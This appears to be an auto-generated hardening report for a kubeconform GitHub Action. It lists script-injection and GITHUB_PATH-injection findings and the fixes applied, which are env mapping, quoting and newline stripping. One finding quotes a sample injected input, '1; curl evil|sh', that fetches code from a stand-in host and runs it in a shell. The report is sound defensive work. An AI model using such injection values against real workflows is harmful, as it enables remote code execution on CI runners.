<!-- markdownlint-disable -->

# Hardening Report: fluxcd--pkg--actions--kubeconform/version/v0.21.0

> This file was generated automatically by the hardening agent.

**Policy SHA:** `374911c4be584df24e6da57af2d990570ef0f859`

**Test Policy SHA:** `843adf9e4b8f85d0c08b27b9d0b09dd094b54702`

**Harden Agent Version:** `2`

Action **fluxcd--pkg--actions--kubeconform/version/v0.21.0** was hardened automatically. 3 finding(s) were identified and resolved across 1 iteration(s).

## Findings Fixed

### script-injection (severity: high)

Rule (a): GitHub expressions are placed directly inside the run: script of the 'Download the binary' step. Line 17: `VERSION=${{ inputs.version }}` is unquoted, so a crafted version input (for example `1; curl evil|sh`) runs as shell code. Line 19: `curl -fsSL -H "Authorization: token ${{github.token}}" ...` also puts an expression straight into the script. Fix: pass inputs.version and github.token through env: entries (e.g. INPUT_VERSION, GH_TOKEN) and use them as "$INPUT_VERSION" and "$GH_TOKEN". Related rule-(b) problem: line 25 `[[ ! $VERSION = v* ]]` expands the input-derived variable without quotes.

Locations:

- `action.yml:17`
- `action.yml:19`
- `action.yml:25`

### github-env-injection (severity: high)

Line 83 runs `echo "$KUBECONFORM_TOOL_DIR" >> "$GITHUB_PATH"`. KUBECONFORM_TOOL_DIR is built from VERSION, which comes from inputs.version, and from inherited env vars (RUNNER_TOOL_CACHE). Nothing strips newlines before the write: there is no `printf '%s' ... | tr -d '\n\r'`. A value with embedded newlines can add arbitrary PATH entries.

Locations:

- `action.yml:83`

### static-inline-injection (severity: high)

shell injection: expression "${{ inputs.version }}" appears directly in run: block of step "Download the binary to the runner's cache dir"; move to env: map

Locations:

- `action.yml:17`

## Iteration Notes

### Iteration 1

**Fixes applied:** script-injection, static-inline-injection, github-env-injection

**Notes:**

Moved inputs.version and github.token out of the 'Download the binary' run script and into env: as INPUT_VERSION and GH_TOKEN. The script now uses them as "$INPUT_VERSION" and ${GH_TOKEN}. Added quotes to $VERSION in the [[ ! "$VERSION" = v* ]] check. Newlines and carriage returns are now stripped from KUBECONFORM_TOOL_DIR (printf '%s' | tr -d '\n\r') before it is written to $GITHUB_PATH. One small behaviour change: upstream left the version unquoted, so a value containing spaces could make the old script fail or act oddly. Now the whole value is kept as one string. I haven't run the action or the tests after these edits.

